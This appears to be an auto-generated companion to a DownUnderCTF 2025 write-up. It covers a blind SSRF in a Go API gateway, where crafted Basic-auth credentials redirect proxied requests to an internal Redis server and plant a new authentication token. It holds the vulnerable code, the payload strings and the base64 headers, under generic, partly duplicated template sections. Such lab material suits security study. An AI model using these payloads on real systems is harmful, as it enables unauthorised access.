# Part 1: Blind SSRF to Redis to Create a New Authentication Token

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-96D5872087A15C35`
> Repository: downunderctf/Challenges_2025_Public
> Original path: web/off_dah_rails_m8/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/off_dah_rails_m8/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Challenges 2025 Public
**Difficulty:** 

## Description

off dah rails m8 ============ This challenge consists of two web components: 1. An API gateway that validates the Authorization: Basic header that uses Redis for storing API tokens. 2. A minimal rails web application that uses the same Redis server for validating authentication. The following goes through the steps for solving this challenge.

## Concept

off dah rails m8 ============ This challenge consists of two web components: 1. An API gateway that validates the Authorization: Basic header that uses Redis for storing API tokens. 2. A minimal rails web application that uses the same Redis server for validating authentication. The following goes through the steps for solving this challenge.

## Objective

Reproduce the documented solution for Part 1: Blind SSRF to Redis to Create a New Authentication Token and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```go
...
func ValidateAuthToken(req *http.Request) (bool, error) {
	u, p, ok := req.BasicAuth()
	if !ok {
		return false, fmt.Errorf("missing auth header")
	}

	res, err := rdb.Get(ctx, u).Result() 
	if err != nil {
		return false, err
	}
	return subtle.ConstantTimeCompare([]byte(p), []byte(res)) == 1, nil 
}

func proxiedUrl(ou string) (newUrl string) {
	re := regexp.MustCompile(`^(https?://)(.*)(/.*)$`) 
	newUrl = re.ReplaceAllString(ou, rewriteURL)
	return newUrl
}

func buildAbsUrl(req *http.Request) (absUrl string, err error) {
	ba := ""
	u, p, ok := req.BasicAuth()
	if ok {
		ba = u + ":" + p + "@" 
	}

	return fmt.Sprintf("http://%s%s%s", ba, req.Host, req.URL.RequestURI()), nil 
}

func ProxyHandler(w http.ResponseWriter, req *http.Request) {
	if req.Header.Get(proxiedHeader) != "" {
		http.Error(w, "bad gateway", http.StatusBadGateway)
		return
	}
	ar, err := ValidateAuthToken(req)
	if err != nil || !ar {
		http.Error(w, "invalid authentication token", http.StatusForbidden) 
    
	}
	absUrl, err := buildAbsUrl(req)
	if err != nil {
		http.Error(w, "internal server error", http.StatusInternalServerError)
		return
	}
	newUrl := proxiedUrl(absUrl)
	newReq, err := http.NewRequest(req.Method, newUrl, req.Body)
	if err != nil {
		http.Error(w, "bad gateway", http.StatusBadGateway)
		return
	}

	for k, vs := range req.Header {
		if k == "Host" || k == proxiedHeader {
			continue
		}
		newReq.Header.Add(k, vs[0])
	}

	newReq.Header.Add(proxiedHeader, "true")
	client := &http.Client{
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	res, err := client.Do(newReq) 
	...
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```go
"mr:fatmonke@127.0.0.1:6379/#\n"
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
GET /test HTTP/1.1
Host: 127.0.0.1:1337
Authorization: Basic bXI6ZmF0bW9ua2VAMTI3LjAuMC4xOjYzNzkvIwo=
User-Agent: curl/7.81.0
Accept: */*
Connection: keep-alive

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```go
"mr:fatmonke@127.0.0.1:6379/hacker-user#\n"
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
SET / HTTP/1.1
Host: 127.0.0.1:1337
Authorization: Basic bXI6ZmF0bW9ua2VAMTI3LjAuMC4xOjYzNzkvaGFja2VyLXVzZXIjCg==
User-Agent: curl/7.81.0
Accept: */*
Connection: keep-alive
Content-Length: 0

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
127.0.0.1:6379> get /hacker-user
"HTTP/1.1"

## Source

- Repository: `downunderctf/Challenges_2025_Public`
- Path: `web/off_dah_rails_m8/solve/WRITEUP.md`
- Commit: `f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b`
- URL: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/off_dah_rails_m8/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
